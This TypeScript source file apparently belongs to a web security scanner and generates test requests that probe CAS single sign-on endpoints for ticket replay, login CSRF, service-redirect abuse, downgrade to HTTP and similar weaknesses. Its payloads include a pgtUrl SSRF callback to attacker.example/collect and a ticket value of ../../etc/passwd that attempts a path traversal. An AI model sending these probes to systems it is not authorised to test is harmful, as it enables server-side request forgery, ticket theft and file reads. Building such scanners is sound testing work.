import type { ComposeRequest } from '../../model'
import { withPath } from '../../bypass'

export type CasSubmodule =
    | 'cas.ticket-replay'
    | 'cas.long-lived-ticket'
    | 'cas.login-csrf'
    | 'cas.service-path-traversal'
    | 'cas.service-origin-change'
    | 'cas.pgturl-ssrf'
    | 'cas.ticket-path-traversal'
    | 'cas.renew-ignored'
    | 'cas.gateway-leaks-auth'
    | 'cas.ticket-validation-no-tls'

export const CAS_SUBMODULES: CasSubmodule[] = [
    'cas.ticket-replay',
    'cas.long-lived-ticket',
    'cas.login-csrf',
    'cas.service-path-traversal',
    'cas.service-origin-change',
    'cas.pgturl-ssrf',
    'cas.ticket-path-traversal',
    'cas.renew-ignored',
    'cas.gateway-leaks-auth',
    'cas.ticket-validation-no-tls'
]

export function casVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['CAS: service ticket', withPath(request, `${base}?ticket=ST-fake`)],
        ['CAS: renew', withPath(request, `${base}?ticket=ST-fake&renew=true`)]
    ]
}

export function casTicketReplay(request: ComposeRequest): [string, ComposeRequest][] {
    // Replay: preserve ticket verbatim
    return [['CAS: ticket replay', request]]
}

export function casLongLivedTicket(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: long-lived ticket', withPath(request, `${base}?ticket=ST-longlived&renew=true`)]]
}

export function casLoginCsrf(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: login CSRF', withPath(request, `${base}?service=https://{{OUT-OF-BAND}}`)]]
}

export function casServicePathTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'CAS: service path traversal',
            withPath(request, `${base}?service=https://example.com/../admin`)
        ]
    ]
}

export function casServiceOriginChange(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'CAS: service origin change',
            withPath(request, `${base}?service=https://{{OUT-OF-BAND}}/cb`)
        ]
    ]
}

export function casPgtUrlSsrf(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['CAS: pgtUrl SSRF', withPath(request, `${base}?pgtUrl=https://attacker.example/collect`)]
    ]
}

export function casTicketPathTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: ticket path traversal', withPath(request, `${base}?ticket=../../etc/passwd`)]]
}

export function casRenewIgnored(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: renew ignored', withPath(request, `${base}?ticket=ST-fake&renew=true`)]]
}

export function casGatewayLeaksAuth(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: gateway leaks auth', withPath(request, `${base}?gateway=true`)]]
}

export function casTicketValidationNoTls(request: ComposeRequest): [string, ComposeRequest][] {
    const url = request.url.replace(/^https:/i, 'http:')
    return [['CAS: ticket validation without TLS', { ...request, url }]]
}

export function categorizedCasVariants(
    request: ComposeRequest,
    module: 'cas' | CasSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const is = (sub: CasSubmodule) => module === 'cas' || module === sub
    const allEnabled = module === 'cas'
    const check = (sub: CasSubmodule) => allEnabled || enabledTests.has(sub)

    const dispatch: [CasSubmodule, () => [string, ComposeRequest][]][] = [
        ['cas.ticket-replay', () => casTicketReplay(request)],
        ['cas.long-lived-ticket', () => casLongLivedTicket(request)],
        ['cas.login-csrf', () => casLoginCsrf(request)],
        ['cas.service-path-traversal', () => casServicePathTraversal(request)],
        ['cas.service-origin-change', () => casServiceOriginChange(request)],
        ['cas.pgturl-ssrf', () => casPgtUrlSsrf(request)],
        ['cas.ticket-path-traversal', () => casTicketPathTraversal(request)],
        ['cas.renew-ignored', () => casRenewIgnored(request)],
        ['cas.gateway-leaks-auth', () => casGatewayLeaksAuth(request)],
        ['cas.ticket-validation-no-tls', () => casTicketValidationNoTls(request)]
    ]

    for (const [sub, fn] of dispatch) {
        if (is(sub) && check(sub)) {
            for (const v of fn()) variants.push(v)
        }
    }
    return variants
}
